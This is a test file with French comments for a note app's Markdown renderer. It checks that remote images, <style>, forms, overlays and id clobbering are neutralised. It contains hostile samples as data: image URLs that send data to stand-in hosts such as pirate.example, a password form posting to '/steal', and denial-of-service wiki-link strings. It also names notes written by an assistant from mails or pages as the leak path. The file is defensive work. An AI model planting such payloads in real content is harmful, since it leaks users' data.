// Une note affichée sur le PC (aperçu, note à côté, carte, document, bilan) ne charge rien d'Internet d'elle-même :
// une note peut venir d'un autre (dossier partagé ou synchronisé, tâche ou carte écrite par l'assistant après un
// mail ou une page), et ![](https://pirate/?d=…) ferait fuir des données sans un clic. Ses images du web deviennent
// « Image distante bloquée », que le bouton « Afficher les images distantes de cette note » montre, pour cette note
// et cette session seulement. Pas de <style>, de <form>, de position:fixed par-dessus la page, ni d'id qui masque
// ceux de la page ; un lien wiki piégé (« [[ » à l'infini) se lit en temps linéaire.
/* global document, getComputedStyle, neutralizeRemote, renderMarkdown, onWebImagesShown, remoteShown -- dans page.evaluate, côté page */
const assert = require('assert');
const fs = require('fs');
const path = require('path');
const [repo] = require('./env').args;

// ---------- sans navigateur : ce que le code de la page promet ----------
const md = fs.readFileSync(path.join(repo, 'public', 'app', 'markdown.js'), 'utf8');
assert.match(md, /FORBID_TAGS: \['style', 'form'\]/, 'ni <style> ni <form> dans une note');
assert.match(md, /SANITIZE_NAMED_PROPS: true/, 'les id et name d\'une note sont préfixés');
assert.match(md, /tpl\.innerHTML = neutralizeRemote\(tpl\.innerHTML\)/, 'toute note passe par neutralizeRemote');
for (const [file, re] of [
  ['public/app/markdown.js', /renderMarkdown\(\$\('#editor'\)\.value, \{ note: state\.current\.id \}\)/],
  ['public/app/side-view.js', /renderMarkdown\(note\.content \|\| '', \{ note: note\.id \}\)/],
  ['public/app/brain.js', /renderMarkdown\(note\.content \|\| '', \{ note: note\.id \}\)/],
]) assert.match(fs.readFileSync(path.join(repo, file), 'utf8'), re, file + ' : le bouton d\'affichage vise la note montrée');
// l'aperçu d'une note intégrée (![[note]]) passe par le même chemin
assert.match(md, /box\.innerHTML = [^\n]*markdownFragment\(inner\)\.innerHTML/);
assert.match(md, /function markdownFragment\([^\n]*\n[^\n]*takeFormulas[^\n]*\n {2}const tpl = noteFragment\(DOMPurify\.sanitize\(marked\.parse\(preprocess\(math\.text\)\), NOTE_PURIFY\), note\);/);
assert.strictEqual(md.match(/marked\.parse\(/g).length, 1, 'un seul chemin du Markdown à la page');
// le DOMPurify livré connaît SANITIZE_NAMED_PROPS (3.0 et plus)
assert.ok(Number(require(path.join(repo, 'node_modules', 'dompurify', 'package.json')).version.split('.')[0]) >= 3);

const skip = (why) => {
  if (process.env.CORTEX_TEST_BROWSER === '1') { console.error('ÉCHEC : navigateur exigé (CORTEX_TEST_BROWSER=1) : ' + why); process.exitCode = 1; return; }
  console.log('render safety: OK (navigateur sauté : ' + why + ')');
};
(async () => {
  let pw;
  try { pw = require('./browser'); } catch { return skip('Playwright absent'); }
  let chrome;
  try { chrome = await pw.chromium.launch(); } catch (e) { return skip(e.message.split('\n')[0]); }
  try {
    const page = await chrome.newPage();
    const asked = [];
    page.on('request', (r) => asked.push(r.url()));
    await page.route('**/*', (r) => (r.request().url().startsWith('http://cortex.test/') ? r.fulfill({ body: '<!doctype html><body></body>', contentType: 'text/html' }) : r.abort()));
    await page.goto('http://cortex.test/');
    for (const f of ['node_modules/marked/lib/marked.umd.js', 'node_modules/dompurify/dist/purify.min.js', 'public/safe-html.js', 'public/icons.js', 'public/props.js', 'public/note-view.js']) await page.addScriptTag({ content: fs.readFileSync(path.join(repo, f), 'utf8') });
    await page.addScriptTag({ content: "const $ = () => ({ addEventListener() {} }); const IMG_EXT = /\\.(png|jpe?g|gif|webp|svg)$/i; const esc = (s) => String(s).replace(/[&<>\"']/g, (c) => '&#' + c.charCodeAt(0) + ';'); const resolve = () => null;" });
    await page.addScriptTag({ content: md });
    const outside = () => asked.filter((u) => !u.startsWith('http://cortex.test/'));

    // --- une image du web dans une note : rien n'est demandé, un repère et le bouton à la place
    const note = 'Courses\n\n![](https://pirate.example/a.png?d=adresse)\n\n<img src="https://pirate2.example/b.png"> <img src="/file/ok.png">';
    const first = await page.evaluate((src) => {
      const host = document.createElement('div');
      host.id = 'host';
      document.body.append(host);
      const draw = () => { host.innerHTML = renderMarkdown(src, { note: 'Courses' }); };
      draw();
      onWebImagesShown(host, draw);
      return { off: host.querySelectorAll('.web-img-off').length, text: host.querySelector('.web-img-off')?.textContent, button: host.querySelector('[data-show-web]')?.textContent, imgs: [...host.querySelectorAll('img')].map((i) => i.getAttribute('src')) };
    }, note);
    await page.waitForTimeout(400);
    assert.deepStrictEqual(outside(), [], 'rien d\'Internet à l\'ouverture');
    assert.strictEqual(first.off, 2, 'un repère par image du web');
    assert.strictEqual(first.text, 'Image distante bloquée');
    assert.strictEqual(first.button, 'Afficher les images distantes de cette note');
    assert.deepStrictEqual(first.imgs, ['/file/ok.png'], 'une image du dossier de notes reste');

    // --- un autre rendu ne les montre pas tout seul, une autre note non plus
    await page.evaluate((src) => { document.getElementById('host').innerHTML = renderMarkdown(src, { note: 'Courses' }); }, note);
    await page.waitForTimeout(200);
    assert.deepStrictEqual(outside(), [], 'jamais affiché tout seul');

    // --- le clic : cette note seulement, pour la session
    await page.click('[data-show-web]');
    await page.waitForTimeout(400);
    const after = await page.evaluate(() => ({ imgs: [...document.querySelectorAll('#host img')].map((i) => i.getAttribute('src')), bar: Boolean(document.querySelector('#host [data-show-web]')), shown: [...remoteShown] }));
    assert.deepStrictEqual(after.shown, ['Courses']);
    assert.ok(!after.bar, 'plus de bouton');
    assert.ok(after.imgs.includes('https://pirate.example/a.png?d=adresse') && after.imgs.includes('https://pirate2.example/b.png'), JSON.stringify(after));
    assert.ok(outside().some((u) => u.startsWith('https://pirate.example/')), 'chargées après le clic');
    asked.length = 0;
    const other = await page.evaluate((src) => { const d = document.createElement('div'); d.innerHTML = renderMarkdown(src, { note: 'Autre' }); document.body.append(d); return d.querySelectorAll('.web-img-off').length; }, note);
    await page.waitForTimeout(300);
    assert.strictEqual(other, 2, 'une autre note reste bloquée');
    assert.deepStrictEqual(outside(), []);

    // --- une réponse de l'assistant ou une carte : toujours bloquée, sans bouton
    const answer = await page.evaluate((src) => { const d = document.createElement('div'); d.innerHTML = neutralizeRemote(renderMarkdown(src)); document.body.append(d); return { off: d.querySelectorAll('.web-img-off').length, button: Boolean(d.querySelector('[data-show-web]')) }; }, note);
    await page.waitForTimeout(300);
    assert.deepStrictEqual(answer, { off: 2, button: false });
    assert.deepStrictEqual(outside(), []);

    // --- habillage de la page, formulaires, id de la page, zones d'image
    const hostile = [
      '<style>body{display:none} .sidebar{background:url(https://pirate.example/s.png)}</style>',
      '<div id="over" style="position:fixed;inset:0;z-index:99999;color:red">OVERLAY</div>',
      '<div style="position: STICKY; top:0">collé</div><div style="position:absolute;left:0">absolu</div>',
      '<textarea id="aiInput">x</textarea><input name="aiInput">',
      '<form action="https://pirate.example/steal"><input name="p" type="password"><button>OK</button></form>',
      '<img src="/file/carte.png" usemap="#m"><map name="m"><area shape="rect" coords="0,0,9,9" href="https://pirate.example/zone"><area shape="rect" coords="0,0,9,9" href="/api/note?id=x"></map>',
    ].join('\n\n');
    const h = await page.evaluate((src) => {
      const d = document.createElement('div');
      d.innerHTML = renderMarkdown(src, { note: 'Piège' });
      document.body.append(d);
      const over = d.querySelector('[id$="over"]');
      return {
        style: d.querySelectorAll('style').length,
        bodyShown: getComputedStyle(document.body).display,
        over: over?.getAttribute('style'),
        overId: over?.id,
        positions: [...d.querySelectorAll('[style]')].map((e) => getComputedStyle(e).position),
        aiInput: document.getElementById('aiInput'),
        named: d.querySelector('input[name]')?.getAttribute('name'),
        form: d.querySelectorAll('form').length,
        password: d.querySelectorAll('input[type=password]').length,
        areas: [...d.querySelectorAll('area')].map((a) => [a.getAttribute('href'), a.getAttribute('target'), a.getAttribute('rel')]),
      };
    }, hostile);
    assert.strictEqual(h.style, 0, 'pas de <style>');
    assert.strictEqual(h.bodyShown, 'block', 'la page reste visible');
    assert.strictEqual(h.over, 'inset: 0px; color: red;', 'position:fixed et z-index retirés, le reste gardé');
    assert.ok(h.positions.every((p) => p === 'static'), JSON.stringify(h.positions));
    assert.strictEqual(h.overId, 'user-content-over', 'un id de note est préfixé');
    assert.strictEqual(h.aiInput, null, 'une note ne masque pas #aiInput');
    assert.strictEqual(h.named, 'user-content-aiInput');
    assert.strictEqual(h.form, 0, 'pas de formulaire');
    assert.deepStrictEqual(h.areas, [['https://pirate.example/zone', '_blank', 'noopener noreferrer'], [null, null, null]], 'une zone d\'image comme un lien');

    // --- lien wiki piégé : temps linéaire
    for (const evil of ['[['.repeat(60000), '[[a#'.repeat(30000), '[[a|'.repeat(30000), '[[a#b|'.repeat(20000)]) {
      const ms = await page.evaluate((src) => { const t = performance.now(); renderMarkdown('# note\n' + src); return performance.now() - t; }, evil);
      assert.ok(ms < 3000, `${evil.slice(0, 6)}… rendu en ${Math.round(ms)} ms`);
    }
    // et un vrai lien wiki se lit toujours
    const wl = await page.evaluate(() => { const d = document.createElement('div'); d.innerHTML = renderMarkdown('Voir [[Cours/TP 3#Partie 2|le TP]]'); return [d.querySelector('.wikilink')?.dataset.target, d.querySelector('.wikilink')?.dataset.anchor, d.querySelector('.wikilink')?.textContent]; });
    assert.deepStrictEqual(wl, ['Cours/TP 3', 'Partie 2', 'le TP']);
    assert.deepStrictEqual(outside(), [], 'rien d\'Internet');
  } finally { await chrome.close(); }
  console.log('render safety: OK');
})().catch((e) => { console.error(e); process.exit(1); });
